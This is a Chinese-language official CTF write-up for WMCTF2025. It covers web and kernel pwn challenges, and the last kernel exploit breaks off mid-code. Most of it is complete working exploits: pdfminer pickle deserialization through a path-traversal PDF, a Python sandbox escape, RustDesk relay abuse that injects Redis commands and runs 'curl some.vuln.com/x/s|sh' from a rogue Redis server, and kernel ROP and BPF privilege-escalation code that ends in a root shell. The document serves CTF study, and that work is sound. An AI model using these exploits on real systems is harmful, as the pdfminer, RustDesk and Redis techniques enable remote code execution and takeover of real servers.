<!-- 来源：https://blog.wm-team.cn/index.php/archives/86/ ｜ 抓取：2026-10-13 17:49 ｜ 发布：2025-09-26 -->
# WMCTF2025 Official WriteUp - W&M Team

> 赛事：2025WMCTF ｜ 方向：collections ｜ 原文：https://blog.wm-team.cn/index.php/archives/86/
> 发布日期：2025-09-26 ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

## WMCTF2025 Official WriteUp

Web pdf2text guess safeline Ezparquet Rustdesk笑传之change client backend

pdf2text

guess

safeline

Ezparquet

Rustdesk笑传之change client backend

Pwn wm_easyker 漏洞 wm_easynetlink wm_easynetlink wm_eat_some_qanux PaluSimulator Compile 分析 解题 Aberration Solution Outline wmkpf

wm_easyker 漏洞

漏洞

wm_easynetlink

wm_easynetlink

wm_eat_some_qanux

PaluSimulator Compile 分析 解题

Compile

分析

解题

Aberration Solution Outline

Solution Outline

wmkpf

Crypto SplitMaster IShowSplit LemonPepper LW3 overview method 1 method 2 stage 1 stage 2 stage 3 LW5

SplitMaster

IShowSplit

LemonPepper

LW3 overview method 1 method 2 stage 1 stage 2 stage 3

overview

method 1

method 2 stage 1 stage 2 stage 3

stage 1

stage 2

stage 3

LW5

Reverse Want2BecomeMagicalGirl catfriend appfriend VideoPlayer 反调试处理+VMP脱壳Dump 法1：TitanHide过反调试 法2：CheatEngine Veh Debugger 寻找OEP 主流程分析

Want2BecomeMagicalGirl

catfriend

appfriend

VideoPlayer 反调试处理+VMP脱壳Dump 法1：TitanHide过反调试 法2：CheatEngine Veh Debugger 寻找OEP 主流程分析

反调试处理+VMP脱壳Dump 法1：TitanHide过反调试 法2：CheatEngine Veh Debugger 寻找OEP

法1：TitanHide过反调试

法2：CheatEngine Veh Debugger

寻找OEP

主流程分析

Misc Shopping company & phishing email Voice_hacker GitHacker

Shopping company & phishing email

Voice_hacker

GitHacker

## Web

### pdf2text

pdfminer 这个库内部使用了pickle.loads

询问一下copilot该如何触发 CMapDB 的 _load_data 方法

给出的 poc.pdf 如下

```
%PDF-1.4
1 0 obj
<< /Type /Catalog
 /Pages 2 0 R
>>
endobj
2 0 obj
<< /Type /Pages
 /Kids [3 0 R]
 /Count 1
>>
endobj
3 0 obj
<< /Type /Page
 /Parent 2 0 R
 /MediaBox [0 0 612 792]
 /Contents 4 0 R
 /Resources <<
 /Font <<
 /F1 5 0 R
 >>
 >>
>>
endobj
4 0 obj
<< /Length 44 >>
stream
BT
/F1 24 Tf
1 0 0 1 100 700 Tm
<0015> Tj
ET
endstream
endobj
5 0 obj
<<
 /Type /Font
 /Subtype /Type0
 /BaseFont /AdobeSongStd-Light
 /Encoding /Adobe-GB1-0
 /DescendantFonts [6 0 R]
>>
endobj
6 0 obj
<<
 /Type /Font
 /Subtype /CIDFontType0
 /BaseFont /AdobeSongStd-Light
 /CIDSystemInfo <<
 /Registry (Adobe)
 /Ordering (GB1)
 /Supplement 0
 >>
>>
endobj
xref
0 7
0000000000 65535 f 
0000000010 00000 n 
0000000060 00000 n 
0000000117 00000 n 
0000000302 00000 n 
0000000372 00000 n 
0000000484 00000 n 
trailer
<<
 /Root 1 0 R
 /Size 7
>>
startxref
582
%%EOF
```

使用代码验证：

poc.py

```
from pdfminer.high_level import extract_text

text = extract_text('poc.pdf')
print(text)
```

打断点，确实调用了

此时的调用栈

现在已经能够进入 _load_data 方法了，接下来看看如何控制pickle文件的路径。

默认情况下，文件路径有2个：环境变量 CMAP_PATH 表示的路径，和/usr/share/pdfminer/

题目没有给 CMAP_PATH 环境变量，且/usr/share/pdfminer/不可写，所以这两个路径都不能用，需要进行路径穿越。

自然想到把上述poc.pdf中的 /Encoding 改成下面这样

```
/Encoding /../../../../../../../../../../../../../../../../../../evil
```

但是点号和斜杠不会被当做字符串，需要进行16进制或者8进制编码一下：

```
/Encoding /#2e#2e#2f#2e#2e#2f#2e#2e#2f#2e#2e#2f#2e#2e#2f#2e#2e#2fapp#2fa
```

得到的poc.pdf

再次进行验证，可以成功穿越：

现在回到题目，梳理一下思路：

上传一个 gzip 压缩过的 pickle 序列化文件

上传一个使用 CMapDB 加载序列化文件的pdf

但是题目添加了一个限制，得保证上传的文件被pdfminer认为是一个pdf：

```
try:
 # judge if is a pdf
 parser = PDFParser(io.BytesIO(pdf_content))
 doc = PDFDocument(parser)
except Exception as e:
 return str(e), 500
```

这就是难处所在了，pickle序列化文件的格式有严格要求，如何伪装成一个pdf呢？

接下来对原先的 poc.pdf 进行删减，黑盒测试一下什么样的pdf会通过检测

poc.pdf

```
trailer
<<
 /Root 1 0 R
>>
startxref
```

测试脚本，如果不抛出异常说明是合法pdf

```
from pdfminer.pdfparser import PDFParser
from pdfminer.pdfdocument import PDFDocument

parser = PDFParser(open('poc.pdf', 'rb'))
doc = PDFDocument(parser)
```

运行时发现没有报异常，说明上面的是一个合法pdf

接下来考虑如何把上面的数据塞进一个gzip压缩之后的pickle序列化文件

查资料后发现，gzip压缩实际上也是支持注释的，那把上面的pdf内容当做注释塞进去，是不是就可以被认为是pdf了？

下面的代码使用 pigz 压缩工具，生成一个带注释的gzip压缩过的pickle序列化文件

```
import subprocess, base64
data = b'''(S"whoami"
ios
system
.'''
data = base64.b64encode(data).decode()

target_file = 'evil.pickle.gz'
process = subprocess.Popen(
 ['/bin/bash', "-c", 'echo "{}" | base64 -d | pigz --comment "\ntrailer\n<< /Root 1 0 R /Size 1 >>\nstartxref\n" > {}'.format(data, target_file)]
)
process.wait()
```

检测是否是一个pdf，运行后不抛异常，说明检测通过了。

```
from pdfminer.pdfparser import PDFParser
from pdfminer.pdfdocument import PDFDocument

parser = PDFParser(open('evil.pickle.gz', 'rb'))
doc = PDFDocument(parser)
```

以上所有难点都解决了，完整exp如下：

```
import subprocess,requests, base64
from io import BytesIO

url = 'http://192.168.109.128:5005'

data = b'''(S"mkdir /app/static && cat /flag > /app/static/1.txt"
ios
system
.'''
data = base64.b64encode(data).decode()

target_file = 'evilpickle.pickle.gz'
process = subprocess.Popen(
 ['/bin/bash', "-c", 'echo "{}" | base64 -d | pigz --comment "\ntrailer\n<< /Root 1 0 R /Size 1 >>\nstartxref\n" > {}'.format(data, target_file)]
)

process.wait()

res = requests.post(f'{url}/upload', files={
 'file':(target_file, open(target_file,'rb'))
})

print(res.text)

pdf = 'evil.pdf'
res = requests.post(f'{url}/upload', files={
 'file':(pdf, open(pdf, 'rb'))
})

print(res.text)
```

evil.pdf

```
%PDF-1.4
1 0 obj
<< /Type /Catalog
 /Pages 2 0 R
>>
endobj
2 0 obj
<< /Type /Pages
 /Kids [3 0 R]
 /Count 1
>>
endobj
3 0 obj
<< /Type /Page
 /Parent 2 0 R
 /MediaBox [0 0 612 792]
 /Contents 4 0 R
 /Resources <<
 /Font <<
 /F1 5 0 R
 >>
 >>
>>
endobj
4 0 obj
<< /Length 44 >>
stream
BT
/F1 24 Tf
1 0 0 1 100 700 Tm
<0015> Tj
ET
endstream
endobj
5 0 obj
<<
 /Type /Font
 /Subtype /Type0
 /BaseFont /AdobeSongStd-Light
 /Encoding /#2e#2e#2f#2e#2e#2f#2e#2e#2f#2e#2e#2f#2e#2e#2f#2e#2e#2f#2e#2e#2f#2e#2e#2f#2e#2e#2f#2e#2e#2f#2e#2e#2fapp#2fuploads#2fevilpickle
 /DescendantFonts [6 0 R]
>>
endobj
6 0 obj
<<
 /Type /Font
 /Subtype /CIDFontType0
 /BaseFont /AdobeSongStd-Light
 /CIDSystemInfo <<
 /Registry (Adobe)
 /Ordering (GB1)
 /Supplement 0
 >>
>>
endobj
xref
0 7
0000000000 65535 f 
0000000010 00000 n 
0000000060 00000 n 
0000000117 00000 n 
0000000302 00000 n 
0000000372 00000 n 
0000000484 00000 n 
trailer
<<
 /Root 1 0 R
 /Size 7
>>
startxref
582
%%EOF
```

### guess

MT19937 随机数预测

https://github.com/guoql666/pyrandcracker/blob/master/README-zh.md

```
from pyrandcracker import RandCracker
import time, random, requests, json, os
from tqdm import *

rd = random.Random()

url = 'http://1c2d3e8d-10d4-4740-9ad9-36494db51b22.wmctf-ins.wm-team.cn'

data = []

for i in tqdm(range(624)):

 res = requests.post(f'{url}/register', json={
 'username':str(os.urandom(10)),
 'password':'123'
 })

 try:
 user_id = res.json()['user_id']
 except Exception as e:
 print(res.text)

 time.sleep(0.1)
 data.append(int(user_id))

# 初始化随机数生成器

# 初始化预测器
rc = RandCracker()

# data = [rd.getrandbits(32) for _ in range(624)]
for num in data:
 # 提交共计312 * 64 = 19968位
 rc.submit(num)
# 检查是否可解并自动求解
rc.check()

key = rc.rnd.getrandbits(32)
print(f"predict next random number is {key}")

payload = '''
[k for i,k in enumerate({}.__class__.__base__.__subclasses__()) if '__init__' in k.__dict__ and 'wrapper' not in k.__init__.__str__()][0].__init__.__globals__['__builtins__']['__import__']('os').system('mkdir /app/static/ && cat /flag > /app/static/1.txt')
'''

res = requests.post(f'{url}/api', json={
 'key': key,
 'payload':payload
})

print(res.text)
```

### safeline

和出题人协商后该题暂不放出WriteUp

### Ezparquet

和出题人协商后该题暂不放出WriteUp，待官方发布新版本修复漏洞后补充WriteUp

### Rustdesk笑传之change client backend

题目为一台安装有Redis和Rustdesk受控端客户端的Linux服务器。

题目给出了靶机服务器的Rustdesk客户端ID，并且给出了靶机服务器使用的Redis版本（5.0.7）。

附件中给出Rustdesk客户端为最新版（1.4.1），Rustdesk服务器为最新版（1.1.14）。Rustdesk客户端主控端和受控端使用同一个安装包。

尝试本地安装Rustdesk客户端连接目标服务器ID可以发现，主控端任何连接都需要服务器Key才能开始，而题目不给出服务器Key。

Rustdesk开源版本服务器分为两个部分，hbbs（rendezvous_server，集合服务器）负责ID管理，hbbr（relay_server，中继服务器）负责中继通信。

审计hbbr源码可以发现，默认情况下它并不验证Key。 在https://github.com/rustdesk/rustdesk-server/blob/1.1.14/src/relay_server.rs#L430 中仅当 !key.is_empty() 时验证key，key在启动时通过命令行传入或读取环境变量KEY的值https://github.com/rustdesk/rustdesk-server/blob/1.1.14/src/hbbr.rs#L41 ，然后对key进行base64解码或当key是-时生成新的key https://github.com/rustdesk/rustdesk-server/blob/1.1.14/src/relay_server.rs#L576 。默认情况下，命令行参数不存在key，环境变量也不存在KEY，所以key解码后的值是空值，不进行Key验证。（本题目并不需要利用hbbr）

审计hbbs源码发现， handle_punch_hole_request 函数中实现了对key的验证 https://github.com/rustdesk/rustdesk-server/blob/master/src/rendezvous_server.rs#L682 ，但是除此之外，其它函数并没有验证key。

那么其他函数有什么用呢？在 handle_tcp 函数中可以看到 https://github.com/rustdesk/rustdesk-server/blob/master/src/rendezvous_server.rs#L484 ，hbbs一共会响应这几种 rendevous_message 消息：

```
rendezvous_message::Union::PunchHoleRequest
rendezvous_message::Union::RequestRelay
rendezvous_message::Union::RelayResponse
rendezvous_message::Union::PunchHoleSent
rendezvous_message::Union::LocalAddr
rendezvous_message::Union::TestNatRequest
rendezvous_message::Union::RegisterPk
```

其中只有响应PunchHoleRequest消息时验证Key。

抓包分析或分析源码可得知，正常情况下，主控端连接受控端都要先向hbbs发PunchHoleRequest消息，然后根据NAT情况考虑打洞、中继或直接内网连接等（hbbs具体逻辑在 handle_punch_hole_request 中，客户端逻辑在 https://github.com/rustdesk/rustdesk/blob/1.4.1/src/rendezvous_mediator.rs#L554 ）。

如果主控客户端决定使用中继，将会向hbbs发送RequestRelay消息，hbbs转发给peer，然后主控客户端和受控客户端同时向hbbr服务器使用同一个uuid连接。

这就带来了两个问题：

主控客户端和受控客户端连接的hbbr服务器是哪一个？

uuid是在哪决定的？

继续分析RequestRelay消息。hbbs响应RequestRelay消息时，会根据传入的peer id在内存中寻找Peer，如果寻找到Peer存在，那么将RequestRelay消息原封不动的转发给peer https://github.com/rustdesk/rustdesk-server/blob/master/src/rendezvous_server.rs#L498 。

接着看客户端收到RequestRelay消息会如何处理：

https://github.com/rustdesk/rustdesk/blob/1.4.1/src/rendezvous_mediator.rs#L413 一直往下走到 https://github.com/rustdesk/rustdesk/blob/1.4.1/src/server.rs#L278 ，会发现：收到RequestRelay消息的客户端（受控端）使用收到的RequestRelay消息里的relay_server，打开一个tcp连接，然后向这个tcp连接发送一个RequestRelay消息，这个消息里包含有licence_key（即本地客户端填写的服务器Key）和消息里收到的uuid。

因此，可以回答之前提出的两个问题：

主控客户端和受控客户端连接的hbbr服务器是由主控客户端提出的，通过RequestRelay消息发送给受控客户端。

uuid是由主控客户端决定的，通过RequestRelay消息发送给受控客户端。

综上，这就带来了三个问题：

主控客户端如果直接发送RequestRelay消息而不发送PunchHoleRequest消息，就绕过了hbbs的key检测。

主控客户端如果直接发送RequestRelay消息而不发送PunchHoleRequest消息，就绕过了hbbs的key检测。

主控客户端可以任意指定hbbr的地址，如果hbbr的地址指向本地的无密码redis服务器...

主控客户端可以任意指定hbbr的地址，如果hbbr的地址指向本地的无密码redis服务器...

主控客户端可以任意指定uuid，Protobuf消息字符串会明文传输，如果uuid里包含换行符和redis命令...

主控客户端可以任意指定uuid，Protobuf消息字符串会明文传输，如果uuid里包含换行符和redis命令...

因为受控端发送的RequestRelay消息里包含有licence_key（即受控端本地填写的服务器Key），如果受控端本地填写了服务器Key，可以泄露受控端填写的服务器Key到任意tcp端点。（本题中，受控端没有填写服务器Key，因此无法利用这一点）

因为受控端发送的RequestRelay消息里包含有licence_key（即受控端本地填写的服务器Key），如果受控端本地填写了服务器Key，可以泄露受控端填写的服务器Key到任意tcp端点。（本题中，受控端没有填写服务器Key，因此无法利用这一点）

因此，编写Python脚本直接发送RequestRelay消息到hbbs，指定靶机的ID，指定relay_server地址为127.0.0.1:6379，指定uuid为redis命令，即可绕过服务器Key，并在本地无密码的redis服务器执行命令。

靶机的redis服务器版本为5.0.7，可以使用主从同步写入恶意模块并执行任意系统命令。

RequestRelay消息本身是protobuf消息，定义位于 https://github.com/rustdesk/hbb_common/blob/main/protos/rendezvous.proto ，使用protoc转换为python protoc rendezvous.proto --python_out=./python ，然后构造消息发送到hbbs即可。

hbbs有tcp和websocket端点，通过websocket发送较tcp更简单。

exp，其中 some.vuln.com 6379 为运行https://github.com/Dliv3/redis-rogue-server的服务器（需要修改默认端口21000）； curl some.vuln.com/x/s|sh 为下载恶意脚本并执行，请替换为您的个人服务器。

```
import time
from websockets.sync.client import connect
import google.protobuf

import rendezvous_pb2 as rendezvous_message

SERVER= "ws://47.96.76.236:21118/"
REMOTE_ID = "202899458"
KEY=None

def send_redis_command(command):

 RendezvousMessage = rendezvous_message.RendezvousMessage

 '''
 message RequestRelay {
 string id = 1;
 string uuid = 2;
 bytes socket_addr = 3;
 string relay_server = 4;
 bool secure = 5;
 string licence_key = 6;
 ConnType conn_type = 7;
 string token = 8;
 }
 '''
 message = rendezvous_message.RendezvousMessage()
 r = rendezvous_message.RequestRelay()

 r.id = REMOTE_ID
 r.uuid = '\r\n'+command+'\r\n'
 r.relay_server = "127.0.0.1:6379"
 r.secure = False
 if KEY:
 r.licence_key=KEY

 message.request_relay.CopyFrom(r)

 print("===== The message to send =====")
 print(message)
 print("================================")
 toString = message.SerializeToString()

 def hello():
 with connect(SERVER) as websocket:
 websocket.send(toString)
 raw_data = websocket.recv()
 message = RendezvousMessage()
 message.ParseFromString(raw_data)
 print("===== The received message =====")
 print(message)
 print("================================")

 hello()

send_redis_command("slaveof some.vuln.com 6379")

time.sleep(5)

#Add spaces to prevent "'" from appearing in the protobuf binary
send_redis_command("module load /var/lib/redis/dump.rdb ")
time.sleep(1)
send_redis_command('system.exec "curl some.vuln.com/x/s|sh"')
```

## Pwn

### wm_easyker

#### 漏洞

该题目的漏洞比较明显,可以任意地址读一次,并且可以控制rsp寄存器的值，漏洞来源于sctf2023中的 sycrop ，但是区别在于该题目使用的内核为 6.6.98 ,正如原题目中所述，在linux 6.2之后, per cpu entry area加入了随机化，因此原文章中的利用手法就不再适用了，同时还关闭了 -enable-kvm 、 --cpu host ，使得entry_bleed也不再适用。间接disable掉了 ret2dir 方法的利用。

这里我们采用 u1f383发现的利用手法来进行利用

该利用手法简言之就是可以控制&input_pool.hash.buf中的内容，并且input_pool是可以通过泄露kernel_base来计算出来的。知道这种方法，利用也就变的简单了。

通过调试我们发现，我们数据的u64[0x1fff9]偏移处非常大概率会被写入到&input_pool.hash.buf中，因此可以通过多次尝试来提高正确率。

原文章提到了该利用手法的两个限制，即buf中的内容并不是持久化的以及写入数据的位置是随机的(即不知道我们写入的数据哪一部分会被写入到&input_pool.hash.buf中)，同时文中也提出了解决方案, 因此也可以使用文章中的解决方案来进行更加稳定的利用。

原文章提到了该利用手法的两个限制，即buf中的内容并不是持久化的以及写入数据的位置是随机的(即不知道我们写入的数据哪一部分会被写入到&input_pool.hash.buf中)，同时文中也提出了解决方案, 因此也可以使用文章中的解决方案来进行更加稳定的利用。

接着我们可以通过控制rsp来跳到&input_pool.hash.buf上面，在上面写入rop_chain来调用copy_from_user进行"栈"拓展, 接着再接一段rop chain，然后可以使用 kylebot 提出的 telefork 方法来返回用户态。

完整exp如下

banzi.h

```
#include <banzi.h>

#define AAR 0x8888
#define JAW 0x9999
#define WRITE_RANDOM_SIZE 0x100000ul

struct in_args {
 uint64_t addr;
 char* buf;
};
struct jmp_args {
 uint64_t addr;
};
int fd = -1;
int aar(uint64_t addr, char* buf) {
 struct in_args args = { .addr = addr, .buf = buf };
 int ret = ioctl(fd, AAR, &args);
 if (ret < 0) {
 loge("Failed to read from kernel: %s", strerror(errno));
 return -1;
 }
 return 0;

}
int jmp_address(uint64_t addr) {
 struct jmp_args args = { .addr = addr };
 int ret = ioctl(fd, JAW, &args);
 if (ret < 0) {
 loge("Failed to jump to address: %s", strerror(errno));
 return -1;
 }
 return 0;
}

int main() {
 int random_fd = -1;
 unsigned long* random_data;
 fd = open("/dev/wmeasyker", O_RDWR);
 if (fd < 0) {
 loge("Failed to open /dev/wmeasyker");
 return 1;
 }
 char* buf = calloc(1, 0x20000);
 aar(0xfffffe0000000004, buf);
 kernel_base = *(uint64_t*)(buf);
 kernel_base = kernel_base - 0x1008e00;
 logi("Kernel base: 0x%lx", kernel_base);
 uint64_t input_pool_addr = kernel_base + (0xffffffff82bd1780 - 0xffffffff81000000);
 logi("Input pool address: 0x%lx", input_pool_addr);
 SYSCHK(random_fd = open("/dev/random", O_WRONLY));
 SYSCHK(random_data = mmap(NULL, WRITE_RANDOM_SIZE, PROT_READ | PROT_WRITE, MAP_ANONYMOUS | MAP_PRIVATE, -1, 0));
 memset(buf, '\x00', 0x1000);
 uint64_t* addr = buf;
 uint64_t index = 0;
 // commit_creds(&init_cred);
 addr[index++] = kernel_base + (0xffffffff81081c4d - 0xffffffff81000000); // pop_rdi_ret
 addr[index++] = kernel_base + (0xffffffff82a50f60 - 0xffffffff81000000); // init_cred
 addr[index++] = kernel_base + (0xffffffff810c38b0 - 0xffffffff81000000); // commit_creds
 // switch_task_namespaces(find_task_by_vpid(1), &init_nsproxy);
 addr[index++] = kernel_base + (0xffffffff81081c4d - 0xffffffff81000000); // pop_rdi_ret
 addr[index++] = 1;
 addr[index++] = kernel_base + (0xffffffff810b8ce0 - 0xffffffff81000000); // find_task_by_vpid
 addr[index++] = kernel_base + (0xffffffff8106a167 - 0xffffffff81000000); // pop_rbx_ret
 addr[index++] = input_pool_addr + 0x3168 + 0x80; // input_pool_addr
 addr[index++] = kernel_base + (0xffffffff8122fe84 - 0xffffffff81000000); // push rax; jmp qword ptr [rbx];
 addr[index++] = kernel_base + (0xffffffff8125173e - 0xffffffff81000000); // pop_rsi_ret
 addr[index++] = kernel_base + (0xffffffff82a50a80 - 0xffffffff81000000); // init_nsproxy
 addr[index++] = kernel_base + (0xffffffff810c1670 - 0xffffffff81000000); // switch_task_namespaces
 // telefork
 addr[index++] = kernel_base + (0xffffffff8108e7a0 - 0xffffffff81000000); // __x64_sys_vfork
 addr[index++] = kernel_base + (0xffffffff81081c4d - 0xffffffff81000000); // pop_rdi_ret
 addr[index++] = 0x1000000;
 addr[index++] = kernel_base + (0xffffffff8113f6b0 - 0xffffffff81000000); // msleep
 addr[index++] = kernel_base + (0xffffffff81081c4d - 0xffffffff81000000); // pop_rdi_ret
 memset(random_data, 'X', WRITE_RANDOM_SIZE);
 random_data[0x1fff9 - 1] = kernel_base + (0xffffffff81081c4d - 0xffffffff81000000); // pop_rdi_ret
 random_data[0x1fff9] = input_pool_addr + 0x3168;
 random_data[0x1fff9 + 1] = kernel_base + (0xffffffff8125173e - 0xffffffff81000000); // pop_rsi_ret
 random_data[0x1fff9 + 2] = addr; // addr
 random_data[0x1fff9 + 3] = kernel_base + (0xffffffff813115e2 - 0xffffffff81000000); // pop_rdx_ret
 random_data[0x1fff9 + 4] = 0x1000;
 random_data[0x1fff9 + 5] = kernel_base + (0xffffffff815a2730 - 0xffffffff81000000);//copy_from_user
 write(random_fd, random_data, WRITE_RANDOM_SIZE);
 jmp_address(input_pool_addr + 0x30);
 SYSCHK(setns(open("/proc/1/ns/mnt", O_RDONLY), 0));
 char* args[] = { "/bin/sh", "-i", NULL };
 execve(args[0], args, NULL);
}
```

### wm_easynetlink

### wm_easynetlink

该题漏洞为uaf漏洞,可以往随机大小free堆块中的随机偏移处写随机值,漏洞来源于 actf2025-arandom

该题的利用方式来源是 CVE-2025-40364

简单来说,由于我们可以往随机堆块中随机偏移处写随机值,并且bpf_array的size我们是可以控制的,因此我们可以使得该size和前面的随机size相同, free堆块以后就可以使用bpf_array占位free之后的堆块，在过了verify以后往bpf_array随机value地址处写入一个随机值，这样我们运行时就可以得到一个和verify时不同的值，接着我们便可以使用 CVE-2023-2163 中的方法来做任意地址读写。

该题与 actf2025-arandom 的区别在于套了一层netlink和nsjail，因此需要学习netlink的交互,具体可参考下面的两篇文章

Linux generic netlink 自定义内核通信 Linux netlink详解

接下来是nsjail逃逸部分，这里我参考了 ptr-yudai 以及 d3kcache 的方法.

由于我们有任意地址读写,因此可以通过prctl(PR_SET_NAME, "bubblebu")来设置task_struct.comm，然后内存搜索 bubblebu 即可获取task_struct的地址，但是地址范围比较大，因此我们可以缩小我们搜索的范围，可以通过 CVE-2023-2163 来获取当前进程的task_struct,接着通过task_struct我们便可以获取pgd等信息，最后参考 ptr-yudai 以及 d3kcache 中的方法来patch内核地址从而执行shellcode进行nsjail逃逸。

完整exp如下

banzi.h

```
#include <banzi.h>
#include <stdio.h>
#include <stdlib.h>
#include <netlink/genl/genl.h>
#include <netlink/netlink.h>
#include <errno.h>
#include "linux-6.6.98/samples/bpf/bpf_insn.h"
#include <linux/bpf.h>
int famid;
struct nl_sock* nlsock;
#define DELCMD 1
#define ADDCMD 2
#define SHOWCMD 3
#define EDITCMD 4
#define LISTCMD 5
#define ADDONLY 6

uint64_t alloc_size;
uint64_t random_offset;
uint64_t value;
uint64_t kernel_base;

#define PTE_OFFSET 12
#define PMD_OFFSET 21
#define PUD_OFFSET 30
#define PGD_OFFSET 39

#define PT_ENTRY_MASK 0b111111111UL
#define PTE_MASK (PT_ENTRY_MASK << PTE_OFFSET)
#define PMD_MASK (PT_ENTRY_MASK << PMD_OFFSET)
#define PUD_MASK (PT_ENTRY_MASK << PUD_OFFSET)
#define PGD_MASK (PT_ENTRY_MASK << PGD_OFFSET)

#define PTE_ENTRY(addr) ((addr >> 12) & PT_ENTRY_MASK)
#define PMD_ENTRY(addr) ((addr >> 21) & PT_ENTRY_MASK)
#define PUD_ENTRY(addr) ((addr >> 30) & PT_ENTRY_MASK)
#define PGD_ENTRY(addr) ((addr >> 39) & PT_ENTRY_MASK)
#define PAGE_ENTRY(addr) ((addr) & PT_ENTRY_MASK)

#define PAGE_ATTR_RW (1UL << 1)
#define PAGE_ATTR_NX (1UL << 63)
size_t s2, tmp_idx, page_offset_base, vmemmap_base;

int add(unsigned int idx) {
 struct nl_msg* msg;
 int res = 0;
 msg = nlmsg_alloc();
 genlmsg_put(msg, NL_AUTO_PORT, NL_AUTO_SEQ, famid, 0, NLM_F_REQUEST, ADDCMD, 1);
 nla_put_u64(msg, 2, idx);
 res = nl_send_auto(nlsock, msg);
 if (res > 0) {
 logi("send success: %d\n", res);
 }
}
int del(unsigned int idx) {
 struct nl_msg* msg;
 int res = 0;
 msg = nlmsg_alloc();
 genlmsg_put(msg, NL_AUTO_PORT, NL_AUTO_SEQ, famid, 0, NLM_F_REQUEST, DELCMD, 1);
 nla_put_u64(msg, 2, idx);
 res = nl_send_auto(nlsock, msg);
 if (res > 0) {
 logi("send success: %d\n", res);
 }
}

int edit(unsigned int idx) {
 struct nl_msg* msg;
 int res = 0;
 msg = nlmsg_alloc();
 genlmsg_put(msg, NL_AUTO_PORT, NL_AUTO_SEQ, famid, 0, NLM_F_REQUEST, EDITCMD, 1);
 nla_put_u64(msg, 2, idx);
 res = nl_send_auto(nlsock, msg);
 if (res > 0) {
 logi("send success: %d\n", res);
 }
}

int show(unsigned int content, unsigned int addr) {
 //edit cmd
 struct nl_msg* msg;
 int res = 0;
 msg = nlmsg_alloc();
 genlmsg_put(msg, NL_AUTO_PORT, NL_AUTO_SEQ, famid, 0, NLM_F_REQUEST, SHOWCMD, 1);
 nla_put_string(msg, 3, content);
 nla_put_u64(msg, 4, addr);
 res = nl_send_auto(nlsock, msg);
 if (res > 0) {
 logi("send success: %d\n", res);
 }
}

// BPF map address acquisition macro
#define BPF_MAP_GET_ADDR(idx, dst) \
 BPF_MOV64_REG(BPF_REG_1, BPF_REG_9), \
 BPF_MOV64_REG(BPF_REG_2, BPF_REG_10), \
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4), \
 BPF_ST_MEM(BPF_W, BPF_REG_10, -4, idx), \
 BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, \
 BPF_FUNC_map_lookup_elem), \
 BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1), BPF_EXIT_INSN(), \
 BPF_MOV64_REG((dst), BPF_REG_0), BPF_MOV64_IMM(BPF_REG_0, 0)

#define LOG_BUF_SZ (0x10000)
char log_buf[LOG_BUF_SZ];
int map_fd = -1;
int map_fd2 = -1;

// Create BPF maps
int create_bpf_maps() {
 union bpf_attr attr = {};
 union bpf_attr attr2 = {};

 // Create main map
 attr.map_type = BPF_MAP_TYPE_ARRAY;
 attr.key_size = 4;
 attr.value_size = (alloc_size - 0x100 - 0x40);
 attr.max_entries = 1;
 attr.map_flags = BPF_F_RDONLY_PROG;
 map_fd = SYSCHK(syscall(SYS_bpf, BPF_MAP_CREATE, &attr, sizeof(attr)));

 // Create auxiliary map
 attr2.map_type = BPF_MAP_TYPE_ARRAY;
 attr2.key_size = 4;
 attr2.value_size = 0x2000;
 attr2.max_entries = 0x1;
 attr2.inner_map_fd = 0;
 map_fd2 = SYSCHK(syscall(SYS_bpf, BPF_MAP_CREATE, &attr2, sizeof(attr2)));

 // Freeze main map
 union bpf_attr freeze_attr = {};
 freeze_attr.map_fd = map_fd;
 SYSCHK(syscall(SYS_bpf, BPF_MAP_FREEZE, &freeze_attr, sizeof(freeze_attr)));

 return 0;
}

// Create BPF program for stack overflow exploitation
int create_stack_overflow_prog() {
 struct bpf_insn prog[] = {
 BPF_MOV64_REG(BPF_REG_9, BPF_REG_1),

 // Setup map lookup
 BPF_LD_MAP_FD(BPF_REG_1, map_fd),
 BPF_ST_MEM(BPF_W, BPF_REG_10, -4, 0),
 BPF_MOV64_REG(BPF_REG_2, BPF_REG_10),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4),
 BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_map_lookup_elem),
 BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1),
 BPF_EXIT_INSN(),

 BPF_MOV64_REG(BPF_REG_8, BPF_REG_0),
 BPF_LDX_MEM(BPF_DW, BPF_REG_4, BPF_REG_8, random_offset),
 BPF_ALU64_IMM(BPF_AND, BPF_REG_4, 0x1),

 // Setup stack layout for overflow attack
 BPF_ST_MEM(BPF_DW, BPF_REG_10, -8, 0xCAFE), // magic value1
 BPF_ST_MEM(BPF_DW, BPF_REG_10, -16, 0xBACA), // magic value2
 BPF_LD_MAP_FD(BPF_REG_8, map_fd2),
 // *(r10 - 24) = r8
 BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_8, -24),
 BPF_MOV64_REG(BPF_REG_5, BPF_REG_10),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_5, -8),
 BPF_STX_MEM(BPF_DW, BPF_REG_10, BPF_REG_5, -32),

 // Trigger stack overflow
 BPF_MOV64_REG(BPF_REG_1, BPF_REG_9),
 BPF_MOV64_IMM(BPF_REG_2, 0),
 BPF_MOV64_REG(BPF_REG_3, BPF_REG_10),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_3, -40),
 BPF_ALU64_IMM(BPF_ADD, BPF_REG_4, 8),
 BPF_MOV64_IMM(BPF_REG_5, 1),
 BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0, BPF_FUNC_skb_load_bytes_relative),

 // Verify overflow success and extract leaked kernel address
 BPF_LDX_MEM(BPF_DW, BPF_REG_5, BPF_REG_10, -32),
 BPF_LDX_MEM(BPF_DW, BPF_REG_6, BPF_REG_5, 0),
 BPF_LDX_MEM(BPF_DW, BPF_REG_7, BPF_REG_5, -8),

 // Verify magic value
 // BPF_JMP_IMM(BPF_JNE, BPF_REG_6, 0xBACA, 12),

 // Store leaked kernel address
 BPF_LD_MAP_FD(BPF_REG_9, map_fd2),
 BPF_MAP_GET_ADDR(0, BPF_REG_8),
 // *(r8) = r7
 BPF_STX_MEM(BPF_DW, BPF_REG_8, BPF_REG_7, 0),
 BPF_MOV64_IMM(BPF_REG_0, 0),
